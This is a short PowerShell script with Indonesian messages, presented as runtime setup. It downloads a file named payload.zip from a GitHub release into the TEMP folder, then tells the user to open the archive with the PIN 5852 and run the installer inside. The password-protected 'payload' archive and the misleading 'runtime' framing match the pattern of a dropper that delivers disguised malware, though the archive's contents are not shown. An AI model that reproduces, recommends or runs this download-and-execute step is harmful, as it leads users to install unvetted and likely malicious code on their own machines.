$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-5k.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/aniketmahajan007/peroxy-5k/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
